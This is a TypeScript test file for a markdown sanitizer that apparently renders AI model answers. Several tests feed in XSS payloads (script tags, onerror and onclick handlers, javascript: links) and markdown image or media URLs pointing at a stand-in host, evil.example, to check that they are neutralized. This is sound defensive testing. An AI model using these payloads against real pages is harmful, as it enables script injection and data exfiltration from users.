import assert from 'node:assert/strict';
import { test } from 'node:test';

import { JSDOM } from 'jsdom';

// DOMPurify binds to the global window when its module loads, hence the dynamic import.
const { window } = new JSDOM('');
Object.assign(globalThis, { window });
const { codeAsBlock, jsonAsCode, renderMarkdown } = await import('../src/lib/markdown.ts');

/**
 * Rendered answer in a detached element, to query it
 * @param {string} text - raw model output
 * @returns {HTMLElement} - div holding the sanitized HTML
 */
function dom(text: string): HTMLElement {
  const box = window.document.createElement('div');
  box.innerHTML = renderMarkdown(text);
  return box;
}

test('bold, heading and fenced code are formatted', () => {
  const box = dom('### Titre\n\n**gras**\n\n```python\nprint(1)\n```');
  assert.equal(box.querySelector('h3')?.textContent, 'Titre');
  assert.equal(box.querySelector('strong')?.textContent, 'gras');
  assert.equal(box.querySelector('pre code')?.textContent, 'print(1)\n');
});

test('code in a known language is highlighted', () => {
  for (const lang of ['python', 'sql', 'go', 'js', 'ts', 'json', 'bash']) {
    assert.ok(dom(`\`\`\`${lang}\nif true then "x" 1\n\`\`\``).querySelector('pre code span[class^="hljs-"]'), lang);
  }
});

test('code without a known language stays a plain block', () => {
  for (const text of ['```\nif x: "y"\n```', '```cobol\nif x: "y"\n```']) {
    const code = dom(text).querySelector('pre code');
    assert.equal(code?.querySelector('span'), null, text);
    assert.equal(code?.textContent, 'if x: "y"\n', text);
  }
});

test('markup inside a highlighted block stays text', () => {
  const box = dom('```python\nprint("<img src=x onerror=alert(1)>")\n```');
  assert.equal(box.querySelector('img'), null);
  assert.ok(box.querySelector('code')?.textContent?.includes('<img src=x onerror=alert(1)>'));
});

test('a single line break is kept', () => {
  assert.ok(dom('un\ndeux').querySelector('br'));
});

test('a table is formatted', () => {
  const box = dom('| a | b |\n|---|---|\n| 1 | 2 |');
  assert.equal(box.querySelectorAll('td').length, 2);
});

test('raw HTML shows as written, never as markup', () => {
  for (const text of [
    'avant <script>alert(1)</script> après',
    '<b onclick="alert(1)">x</b> <img src="data:image/png;base64,AA" onerror="alert(1)">',
    '<p style="background:url(https://evil.example/x)">a</p><video poster="https://evil.example/p"></video><audio src="https://evil.example/s"></audio>',
    '<a class="btn btn-primary" href="javascript:alert(1)">clé</a>',
  ]) {
    const box = dom(text);
    assert.equal(box.querySelector('script, b, img, video, audio, a, [style], [onclick], [onerror]'), null, text);
    assert.ok(box.textContent?.includes(text.slice(0, 20)), text);
  }
});

test('text that looks like a tag keeps its words', () => {
  assert.equal(dom('une List<String> ou un Promise<void>').textContent?.trim(), 'une List<String> ou un Promise<void>');
});

test('a javascript link keeps its text and loses its target', () => {
  const box = dom('[clic](javascript:alert(1)) ![img](javascript:alert(1))');
  assert.ok(!box.innerHTML.includes('javascript:'));
  assert.ok(box.textContent?.includes('clic'));
});

test('links open in a new tab without access to the opener', () => {
  const link = dom('[doc](https://example.com/a)').querySelector('a');
  assert.equal(link?.getAttribute('target'), '_blank');
  assert.equal(link?.getAttribute('rel'), 'noopener noreferrer');
});

test('a remote image becomes a link and is never loaded', () => {
  const box = dom('![chat](https://evil.example/leak?q=secret)');
  assert.equal(box.querySelector('img'), null);
  const link = box.querySelector('a');
  assert.equal(link?.getAttribute('href'), 'https://evil.example/leak?q=secret');
  assert.equal(link?.textContent, 'Image : chat (evil.example)');
  assert.equal(link?.getAttribute('target'), '_blank');
});

test('an image without alt text still reads as an image link', () => {
  assert.equal(dom('![](https://example.com/a.png)').querySelector('a')?.textContent, 'Image (example.com)');
});

test('an image without a source is a label, not a link to the app', () => {
  const box = dom('![logo]()');
  assert.equal(box.querySelector('a, img'), null);
  assert.equal(box.textContent?.trim(), 'Image : logo');
});

test('an inline data image stays an image', () => {
  assert.equal(dom('![point](data:image/png;base64,AA)').querySelector('img')?.getAttribute('src'), 'data:image/png;base64,AA');
});

test('a JSON answer becomes an indented JSON block', () => {
  const code = dom(jsonAsCode(' {"a":[1,2]} ')).querySelector('pre code');
  assert.equal(code?.textContent, '{\n  "a": [\n    1,\n    2\n  ]\n}\n');
});

test('backticks inside JSON strings keep one block', () => {
  const box = dom(jsonAsCode('{"a":"```x```"}'));
  assert.equal(box.querySelectorAll('pre').length, 1);
  assert.match(box.textContent ?? '', /```x```/);
});

test('JSON that parsing would alter shows as the model wrote it', () => {
  const text = '{"siret": 12345678901234567, "b":1, "2":3, "b":4, "e":"\\u00e9"}';
  assert.equal(dom(jsonAsCode(text)).querySelector('pre code')?.textContent, `${text}\n`);
});

test('text, scalars and invalid JSON stay as they are', () => {
  for (const text of ['Bonjour', '42', '"mot"', '{"a":', '']) assert.equal(jsonAsCode(text), text);
});

test('a linked remote image keeps the outer link', () => {
  const links = dom('[![badge](https://x.example/i.png)](https://site.example/)').querySelectorAll('a');
  assert.equal(links.length, 1);
  assert.equal(links[0].getAttribute('href'), 'https://site.example/');
  assert.equal(links[0].textContent, 'Image : badge (x.example)');
});

test('task list items keep their done state', () => {
  assert.deepEqual([...dom('- [x] fait\n- [ ] à faire').querySelectorAll('li')].map((item) => item.textContent?.trim()), ['☑ fait', '☐ à faire']);
});

test('only highlight classes survive', () => {
  const box = dom('```cobol\nx\n```\n\n```python\nx = 1\n```');
  assert.equal(box.querySelector('pre code')?.hasAttribute('class'), false);
  assert.ok(box.querySelector('pre code span[class^="hljs-"]'));
});

test('bare code shows as a block in the case language', () => {
  const code = dom(codeAsBlock('SELECT a * 2, b * 3\n# total', 'sql')).querySelector('pre code');
  assert.equal(code?.textContent, 'SELECT a * 2, b * 3\n# total\n');
  assert.ok(code?.querySelector('span[class^="hljs-"]'));
});

test('code the model fenced itself or an empty answer stay as they are', () => {
  for (const text of ['Voici :\n```sql\nSELECT 1\n```', '~~~sql\nSELECT 1\n~~~', '  ']) assert.equal(codeAsBlock(text, 'sql'), text);
});

test('backticks inside the code do not count as a fence', () => {
  assert.equal(dom(codeAsBlock('s = "```"\nprint(s * 2)', 'python')).querySelector('pre code')?.textContent, 's = "```"\nprint(s * 2)\n');
});
